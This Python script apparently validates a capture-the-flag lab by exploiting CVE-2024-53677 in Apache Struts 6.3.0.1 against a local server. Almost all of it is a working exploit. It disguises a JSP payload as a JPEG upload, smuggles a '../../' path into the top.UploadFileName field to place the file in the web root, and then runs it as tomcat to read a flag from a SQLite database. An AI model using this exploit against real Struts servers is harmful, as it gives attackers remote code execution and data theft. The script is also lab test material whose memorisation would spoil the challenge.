#!/usr/bin/env python3
"""Targeted, harmless validation of the real Struts 6.3.0.1 legacy upload binding path."""
import argparse
import json
import urllib.request
from pathlib import Path


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", default="http://127.0.0.1:18080")
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    boundary = "----TTPStruttedCVEProbe"
    manifest_path = Path(__file__).resolve().parents[1] / "flags/releases/1.0.0.json"
    expected_web_flag = json.loads(manifest_path.read_text(encoding="utf-8"))["flags"]["web"]
    jsp = (
        b'<%@ page contentType="text/plain" %><%@ page import="java.sql.*" %><% '
        b'Class.forName("org.sqlite.JDBC"); '
        b'try(Connection c=DriverManager.getConnection("jdbc:sqlite:/var/lib/strutted/data/url_mappings.db"); '
        b'PreparedStatement p=c.prepareStatement("SELECT CONFIG_VALUE FROM APP_CONFIG WHERE CONFIG_KEY = \'web_flag\'"); '
        b'ResultSet r=p.executeQuery()){ if(r.next()) out.print("TTP_STRUTS_PROBE:" + '
        b'System.getProperty("user.name") + ":" + r.getString(1)); } %>'
    )
    file_bytes = b"\xff\xd8\xff" + jsp
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="Upload"; filename="probe.jpg"\r\n'
        "Content-Type: image/jpeg\r\n\r\n"
    ).encode() + file_bytes + (
        f"\r\n--{boundary}\r\n"
        'Content-Disposition: form-data; name="top.UploadFileName"\r\n\r\n'
        "../../strutted-ci-probe.jsp"
        f"\r\n--{boundary}--\r\n"
    ).encode()
    req = urllib.request.Request(
        base + "/upload.action",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    with urllib.request.urlopen(req, timeout=15) as response:
        upload_page = response.read().decode("utf-8", "replace")
        assert response.status == 200, "Upload action did not complete"
        assert "Your image is ready" in upload_page, "Legacy upload action rejected the probe"
    with urllib.request.urlopen(base + "/strutted-ci-probe.jsp", timeout=15) as response:
        result = response.read().decode("utf-8", "replace")
        assert response.status == 200
        assert result.strip() == f"TTP_STRUTS_PROBE:tomcat:{expected_web_flag}", (
            "Uploaded JSP did not execute as tomcat and retrieve the SQLite Web Flag: " + repr(result)
        )
    print("CVE-2024-53677 legacy Struts upload path: PASS (JSP executed as tomcat)")


if __name__ == "__main__":
    main()
